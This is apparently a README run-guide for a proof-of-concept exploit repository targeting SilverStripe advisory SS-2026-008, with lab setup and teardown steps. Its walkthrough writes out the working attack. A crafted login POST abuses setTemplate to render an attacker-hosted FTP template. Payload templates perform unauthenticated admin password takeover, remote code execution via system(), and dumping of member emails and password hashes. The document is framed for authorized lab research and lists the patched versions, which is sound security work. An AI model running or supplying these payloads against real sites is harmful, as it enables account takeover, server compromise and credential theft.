# SS-2026-008 — Exploit Run-Guide

How to stand up a vulnerable SilverStripe target and run the exploits in this repo.

> ⚠️ **Vulnerable by design. Authorized testing / research only.** These labs run
> deliberately exploitable software (one gives remote code execution). Run them
> **only** on an isolated host with no inbound exposure.

Exploits here:

| Script | What it does | Lab |
|---|---|---|
| `ss2026008_takeover_poc.sh` | Unauthenticated **admin account takeover** (reset a Member's password, log in) | A `:8091` |
| `ss2026008_rce_poc.sh` | Unauthenticated **remote code execution** (run shell commands) | B `:8092` |
| `ss2026008_poc.sh` | Unauthenticated **database read** (dump any table via `$List`) | A `:8091` |

---

## Requirements

- Docker + Docker Compose
- `curl`, `python3`, and `pyftpdlib` (`pip install pyftpdlib`) — the scripts host
  their own FTP server to deliver the payload.

## 0. Can you run setTemplate????
Do a normal login and just change action_doLogin to action_setTemplate
POST /Security/login/default/LoginForm
If the response contains the following its probably patched :)
Action "setTemplate" not allowed on form (Class: "SilverStripe\Security\MemberAuthenticator\MemberLoginForm")

## 1. Start a vulnerable target

```bash
# Lab A — account takeover + DB read (framework 6.3.9 + template-engine 1.0.2)
cd labs/dbread-ss2026008 && docker compose up -d --build && cd ../..
#   -> http://127.0.0.1:8091

# Lab B — RCE (framework 6.3.9 + genuine template-engine 1.0.0)
cd labs/rce-ss2026008-cve-54721 && docker compose up -d --build && cd ../..
#   -> http://127.0.0.1:8092
```

Each lab builds the DB and seeds a demo admin (`admin@lab.local` / `adminlab`) on
first boot. Wait for the `starting Apache` log line, then the login page answers 200.

## 2. Run an exploit

```bash
# Account takeover: reset the admin's password and log in as them
TARGET=http://127.0.0.1:8091 VICTIM=admin@lab.local ./ss2026008_takeover_poc.sh

# RCE: run a command on the server
TARGET=http://127.0.0.1:8092 CMD='id; uname -a' ./ss2026008_rce_poc.sh

# DB read: dump the Member table (emails + password hashes)
TARGET=http://127.0.0.1:8091 ./ss2026008_poc.sh
```

Useful env vars: `TARGET` (victim URL), `VICTIM` / `NEWPASS` (takeover),
`CMD` (rce), `DATACLASS` (db read), `LISTEN_HOST` (how the container reaches the
FTP the script hosts — defaults to `host.docker.internal`), `FTP_PORT`.

> Note: running the takeover repeatedly can trip SilverStripe's login rate-limiter,
> so the login-confirmation step may report "rate-limited" even though the password
> reset succeeded. Give it a minute, or just log in manually with the printed creds.

## 3. Tear down

```bash
cd labs/dbread-ss2026008        && docker compose down -v && cd ../..
cd labs/rce-ss2026008-cve-54721 && docker compose down -v && cd ../..
```

---

## What the exploit actually does, step by step

Every script performs the same first three steps; only the payload differs.

**Step 0 — Host the malicious template.** The script starts a tiny FTP server on
your machine and drops the payload (`evil.ss`) into it. This is the "server over
there" the target will be tricked into downloading from.

**Step 1 — Grab a CSRF token.** A plain `GET /Security/login`; the script scrapes
the hidden `SecurityID` out of the HTML. No login required — it's a public page.

**Step 2 — Submit the form with two special fields.** One POST:

```
POST /Security/login/default/LoginForm/httpSubmission/forTemplate
Email=x@x.com & Password=x & SecurityID=<token>
action_setTemplate=1                    <- "pretend I clicked a button called setTemplate"
T=ftp://<you>:2121/evil.ss              <- "...and render THIS template"
```

- `action_setTemplate=1` makes SilverStripe call the form's `setTemplate()` method,
  even though we're anonymous (the missing permission check — bug #1).
- `T=ftp://…/evil.ss` is the template to render: a file on our FTP server, which the
  engine accepts because it only checked the `.ss` suffix + "file exists" (bug #2).

**Step 3 — The server fetches and runs our template.** It downloads `evil.ss`,
compiles it to PHP, runs it, and puts the result in the response. What happens next
is whatever we wrote in the template:

**Step 4 — the payload:**

- **Account takeover** (`ss2026008_takeover_poc.sh`):
  ```
  <% loop $List('SilverStripe\Security\Member').filter('Email','<victim>') %>$changePassword('<newpass>')<% end_loop %>
  ```
  `$List('<class>')` loads any table; looping a filtered `Member` lets us call
  `changePassword()` on it, which writes to the DB. The script then logs in with the
  new password to prove the takeover. (Note: the rendered response shows an "error"
  — that's just the method's return value failing to render; the write already
  happened.)

- **RCE** (`ss2026008_rce_poc.sh`, Lab B only):
  ```
  <%t X "{${system('<cmd>')}}" %>
  ```
  On template-engine 1.0.0 the `<%t %>` tag drops the text into the compiled PHP as
  code, so `system('<cmd>')` runs on the server.

- **DB read** (`ss2026008_poc.sh`):
  ```
  <% loop $List('SilverStripe\Security\Member') %>$Email $Password<% end_loop %>
  ```
  Dumps the chosen table straight into the response.

**Step 5 — Read the result.** The script pulls the command output / login result /
database rows out of the HTTP response and prints it. Two web requests, no
credentials.

---

## The fix (so you know what you're testing)

Patched by the November 2026 release: **framework ≥ 6.3.10** and
**template-engine ≥ 1.0.3**. The `<%t %>` RCE specifically was closed earlier, in
template-engine **1.0.1** (June 2026).

## License

MIT (see `LICENSE`). The labs install SilverStripe packages from Packagist at build
time (each under its own upstream license); no third-party source is vendored here.
# SS-2026-008-PoC
